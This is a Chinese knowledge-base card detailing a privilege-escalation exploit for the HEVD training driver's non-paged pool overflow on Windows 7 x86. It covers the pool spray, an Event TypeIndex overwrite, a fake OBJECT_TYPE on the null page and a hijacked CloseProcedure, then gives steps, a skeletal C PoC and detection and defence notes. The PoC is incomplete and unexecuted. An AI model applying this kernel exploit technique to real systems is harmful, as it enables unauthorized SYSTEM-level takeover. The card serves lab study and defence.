---
id: binary-pwn-kernel-hevd-pool-overflow-event-typeindex-nullpage-closeprocedure-lpe
title: HEVD 非分页池溢出：覆写相邻 Event 对象 OBJECT_HEADER.TypeIndex=0，在零页伪造 OBJECT_TYPE 并劫持 CloseProcedure 执行内核 shellcode 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-nonpaged-pool-overflow-event-typeindex-null-page-closeprocedure
tags:
- pwn
- kernel
- windows
- hevd
- pool-overflow
- nonpaged-pool
- object-header
- object-type
- type-index
- zero-page
- close-procedure
- shellcode
- token-steal
- lpe
- ioctl
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1298
  verified_at: '2026-12-15T07:58:26+08:00'
  notes: 已对照原文全文与2张图核对：TriggerPoolOverflow ExAllocatePoolWithTag(NonPagedPool,0x1F8,'Hack')+ProbeForRead(0x1F8)+memcpy(KernelBuffer,UserBuffer,Size)、IOCTL 0x22200F=CTL_CODE(0x22,0x803,METHOD_NEITHER,FILE_ANY_ACCESS)、CreateEventA 0x40块×8=0x200 喷池挖洞、_POOL_HEADER/_OBJECT_HEADER_QUOTA_INFO/OBJECT_HEADER +0x18 且 TypeIndex@+0xC（块内0x24→缓冲区0x21C）、ObGetObjectType 查 ObTypeIndexTable[0] 为零页、NtAllocateVirtualMemory BaseAddress=1 映射零页并写 0x60、CloseProcedure=OBJECT_TYPE+0x60、token 窃取提权，均与原文一致；原文未给受影响版本（Win7 x86 SP1 为环境），无 CVE，未设 affected_versions；dedup 仅命中原卡自身（其余为不同 HEVD 漏洞/不同链），dup-scan 无涉及本卡 pair；frontmatter 无 sources/source_url；标题/别名/正文无赛事名；未复现。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-pool-overflow-event-typeindex-nullpage-closeprocedure-lpe/
draft: false
kb_aliases:
- HEVD PoolOverflow
- 非分页池缓冲区溢出
- Event 对象 TypeIndex 覆写
- ObTypeIndexTable 零页伪造
- CloseProcedure 劫持
- Windows 7 内核池溢出提权
---

## 一句话结论

当驱动把用户可控 `Size` 直接传给 `memcpy` 复制到固定大小（0x1F8）的非分页池块时，可溢出覆盖相邻 Event 对象的 `_POOL_HEADER`/`_OBJECT_HEADER`，把其中 1 字节的 `TypeIndex`（Event 为 0xC）改为 0；Windows 7 的 `ObTypeIndexTable[0]` 恒为 NULL，而用户态可把零页映射为可读写，于是在零页伪造 `_OBJECT_TYPE` 并把 `TypeInfo.CloseProcedure`（OBJECT_TYPE+0x60）指向 shellcode，随后 `CloseHandle` 走 `ObpCloseHandle → ObGetObjectType → CloseProcedure` 调用链，直接以 Ring0 执行用户态 shellcode 窃取 SYSTEM Token 提权。

## 原理

- **漏洞点**：`HEVD.sys` 的 `TriggerPoolOverflow(UserBuffer, Size)` 先 `ExAllocatePoolWithTag(NonPagedPool, 0x1F8, 'Hack')`，只对 `UserBuffer` 做 `ProbeForRead(UserBuffer, 0x1F8, 1)`，随后 `memcpy(KernelBuffer, UserBuffer, Size)` 用的是未校验的用户 `Size`（SECURE 分支才固定复制 0x1F8）。`Size` 大于 0x1F8 即向相邻池块越界写。
- **池块尺寸与堆风水**：该分配含 8 字节池头后的实际块为 0x200（0x1F8 数据 + 8 池头）。`CreateEventA` 创建的 Event 对象在非分页池中的块为 0x40，8 个正好 0x200；先大量申请 Event 铺满池，再以 8 个为一组 `CloseHandle` 释放，形成 0x200 大小的空洞，漏洞分配 `ExAllocatePoolWithTag` 就会复用空洞，使 `KernelBuffer` 紧贴下一个仍被占用的 Event 块，溢出即落到该 Event 对象上。
- **池头/对象头布局**：x86 `_POOL_HEADER` 8 字节：`Ulong1` 含 `PreviousSize`(9bit)/`PoolIndex`(7bit)/`BlockSize`(9bit, 8 字节为单位)/`PoolType`(7bit, Allocated=2)，随后 4 字节 `PoolTag`。Event 块（0x40）中：0x00 `_POOL_HEADER`；0x08 `_OBJECT_HEADER_QUOTA_INFO`（InfoMask 掩码 0x08，其 `NonPagedPoolCharge=0x40` 恰为块大小，可据此定位）；`_OBJECT_HEADER` 位于块内 +0x18，其中 +0x08 为 `Lock`，+0x0C 为 `TypeIndex`（UChar），+0x0E 为 `InfoMask`，+0x18 为 `Body`。因此 Event 的 TypeIndex 位于块内偏移 0x18+0xC = 0x24（相对漏洞缓冲区起始为 0x1F8+0x24 = 0x21C）。溢出数据须在 0x1F8 处伪造合法的池头（PreviousSize=0x40、BlockSize=0x8、PoolType=0x2、PoolTag 如 'Even'），保证后续 `CloseHandle` 释放该 Event 块时 `ExFreePool` 不因池头被破坏而蓝屏。
- **TypeIndex 为何能劫持控制流**：Windows 7 起 `_OBJECT_HEADER` 不再存 `_OBJECT_TYPE*` 指针，只存 1 字节 `TypeIndex`。`ObGetObjectType` 的实现是 `movzx eax, byte ptr [eax-0Ch]; mov eax, [nt!ObTypeIndexTable + eax*4]`。Event 对象 TypeIndex=0xC 指向 `ObTypeIndexTable[0xC]` 的 Event `_OBJECT_TYPE`，其 `TypeInfo.CloseProcedure` 为 0（Event 没有关闭回调）。把 TypeIndex 改成 0 后，取到的是 `ObTypeIndexTable[0]`——Windows 7 中该槽恒为 0，即得到基址 0 的指针，于是 `_OBJECT_TYPE` 完全由零页内容决定。
- **零页伪造 OBJECT_TYPE**：`_OBJECT_TYPE.TypeInfo` 在 +0x28，`_OBJECT_TYPE_INITIALIZER.CloseProcedure` 在 TypeInfo+0x38，即 OBJECT_TYPE+0x60。用户态在 Windows 7 x86 可用 `NtAllocateVirtualMemory` 把零页映射出来（`BaseAddress` 传 1 而非 0，传 0 会被随机分配，传 1 因页对齐落到 0 页），在 0x60 处写入 shellcode 地址；当该 Event 句柄被关闭时，`ObpCloseHandle` 经 `ObGetObjectType(eventBody)` 得到「零页上的假类型」，见 `CloseProcedure != 0` 就调用它，控制流转入 shellcode。
- **提权收尾**：Windows 7 x86 未开 SMEP，shellcode 可直接放在用户态页面；shellcode 取当前 KTHREAD→EPROCESS，沿 `ActiveProcessLinks` 找到 PID=4 的 System 进程并复制其 Token，返回用户态后即可弹出 SYSTEM 权限 cmd。

## 触发条件

- 存在把用户可控 Size 直接传 `memcpy`/`RtlCopyMemory` 写入固定长度非分页池块的驱动路径（HEVD `TriggerPoolOverflow`，IOCTL `0x22200F` = `CTL_CODE(FILE_DEVICE_UNKNOWN=0x22, 0x803, METHOD_NEITHER, FILE_ANY_ACCESS)`），且普通用户可打开设备句柄。
- 目标为 32 位 Windows（原文环境 Windows 7 x86 SP1）；具备 ObTypeIndexTable 用索引查表的机制，且 `ObTypeIndexTable[0]` 为 0。
- 进程能把零页映射为可读写（Windows 7 及更早允许低地址分配；Win8 起禁止，需要改用其他覆写目标）。
- 非分页池布局可用同尺寸句柄对象（Event 等 0x40 块）喷满并挖出 0x200 空洞，令溢出块与目标对象相邻。
- 未开启 SMEP（或 shellcode 放在内核可执行页），且能计算/定位 shellcode 地址与 EPROCESS 偏移。

## 利用步骤

1. `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", GENERIC_READ|GENERIC_WRITE, ...)` 取得设备句柄。
2. `NtAllocateVirtualMemory(INVALID_HANDLE_VALUE, &(PVOID)1, 0, &0x1000, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 申请零页，确认返回基址为 0；准备提权 shellcode 并 `*(DWORD*)0x60 = (DWORD)ShellCode`（伪造 `TypeInfo.CloseProcedure`）。
3. 用 `CreateEventA(NULL, FALSE, FALSE, NULL)` 循环申请 0x1000 个 Event 对象铺满非分页池；再按每 8 个一组 `CloseHandle` 制造 0x200 空洞（8 × 0x40 = 0x200）。
4. 构造溢出缓冲区：在偏移 0x1F8 处写入伪造的 Event 块 `_POOL_HEADER`（`PreviousSize=0x200/8=0x40`，`BlockSize=0x40/8=0x8`，`PoolType=2(Allocated)`，`PoolTag='Even'`），其后保留/伪造对象头，并把块内 0x24 处（缓冲区 0x21C）的 `TypeIndex` 从 0xC 改为 0。
5. `DeviceIoControl(hDevice, 0x22200F, buf, copySize, ...)` 触发 `TriggerPoolOverflow`，溢出覆写紧邻 Event 对象。
6. `CloseHandle` 关闭被覆写的 Event 句柄，触发 `ObpCloseHandle → ObGetObjectType → TypeInfo.CloseProcedure(0x60)` 调用，转入用户态 shellcode；shellcode 将 System Token 写入当前进程。
7. 用户态 `CreateProcess` 打开 cmd（`whoami` 为 SYSTEM），提权完成。

## PoC

```c
#include <Windows.h>

// 关键骨架（按原文步骤整理，长度/偏移为 Win7 x86）
HANDLE hDevice;
HANDLE spray_event[0x1000];

void trigger_handle(void) {
    hDevice = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ | GENERIC_WRITE, NULL, NULL, OPEN_EXISTING, NULL, NULL);
}

void alloc_zero_page(void) {
    PVOID Zero_addr = (PVOID)1;               // 必须传非 0 提示地址才能落到 0 页
    SIZE_T RegionSize = 0x1000;
    void *NtAllocateVirtualMemory = GetProcAddress(GetModuleHandleW(L"ntdll"),
                                                   "NtAllocateVirtualMemory");
    ((NTSTATUS(WINAPI*)(HANDLE, PVOID*, ULONG, PSIZE_T, ULONG, ULONG))NtAllocateVirtualMemory)(
        INVALID_HANDLE_VALUE, &Zero_addr, 0, &RegionSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    *(DWORD*)0x60 = (DWORD)&ShellCode;        // fake _OBJECT_TYPE.TypeInfo.CloseProcedure
}

void pool_spray(void) {
    for (int i = 0; i < 0x1000; i++)
        spray_event[i] = CreateEventA(NULL, FALSE, FALSE, NULL);
    for (int i = 0; i < 0x1000; i++) {
        for (int j = 0; j < 8; j++)           // 8 * 0x40 = 0x200 空洞
            CloseHandle(spray_event[i + j]);
        i += 8;
    }
}

int main(void) {
    DWORD bReturn = 0;
    char buf[0x220] = {0};
    // 0x1F8: 伪造 _POOL_HEADER(PreviousSize=0x40, BlockSize=0x8, PoolType=2, PoolTag='Even')
    // 0x21C: TypeIndex = 0  (块内偏移 0x24)
    trigger_handle();
    alloc_zero_page();
    pool_spray();
    DeviceIoControl(hDevice, 0x22200F, buf, sizeof(buf), NULL, 0, &bReturn, NULL);
    // 之后 CloseHandle 被覆写的 Event 触发 CloseProcedure → shellcode
    // 最后 CreateProcess cmd.exe 拿 SYSTEM shell
    return 0;
}
```

说明：PoC 按原文调试过程与步骤重构的最小骨架，缓冲区偏移 0x1F8/0x21C 与池头字段按原文的 `!pool`/`dt _POOL_HEADER`/`dt _OBJECT_HEADER` 输出推算，原文未给出完整最终 payload 字节；未在本机执行。

## 变体与关联

- 变体：同一思路可覆盖其他带 1 字节 TypeIndex 的对象头（如 Small/Large 对象），把 TypeIndex 指向零页伪造类型，再选择 `CloseProcedure`/`DeleteProcedure` 等回调触发；零页不可用时需换用其他可控地址（如内核池喷射地址）构造假 OBJECT_TYPE。
- 变体：不依赖零页时，也可把溢出目标设为其他相邻对象（如管道、IO 完成对象）并改写其可调用指针；池风水对象可换成其他同尺寸非分页池对象。
- 关联：[[binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal]]（同系列 HEVD 栈溢出 ret2usr 与 token 偏移）、[[binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback]]（HEVD 非分页池 UAF 回调劫持，池喷手法相近）、[[binary-pwn-kernel-nonpaged-pool-spray-ntallocatereserveobject-holes]]（同尺寸非分页池喷/挖洞底层手法）、[[binary-pwn-kernel-hevd-null-pointer-dereference-null-page-callback-shellcode-lpe]]（另一条零页回调用法）、[[binary-pwn-kernel-windows-cng-pool-overflow-pipe-data-queue-token-steal]]（真实 CVE 的非分页池溢出利用链）。
- 边界：Secure 编译分支（固定 Size 复制）、Windows 8+ 禁止零页映射、启用 SMEP/HVCI/内核 CFG、或池块尺寸/对象头布局与示例不同（x64）时需重新设计利用路径。

## 检测与防御

- 检测：驱动把用户可控长度传给池内 `memcpy`/`RtlCopyMemory`；非分页池出现大量 Event 句柄创建后成组关闭并伴随同尺寸池分配（池喷特征）；`_OBJECT_HEADER.TypeIndex` 被改为异常值、对象类型指针落到低地址/用户页；卸载时 `ObGetObjectType` 返回非内核地址。
- 防御：拷贝前校验 `Size` 不大于分配长度，使用 `RtlCopyMemory` 固定长度；内核开启 SMEP/SMAP/KVAS/HVCI 与内核 CFG；Windows 8+ 禁止低地址零页分配；非分页池使用类型隔离池/池配额限制堆风水；严控 `\\.\` 设备访问权限。
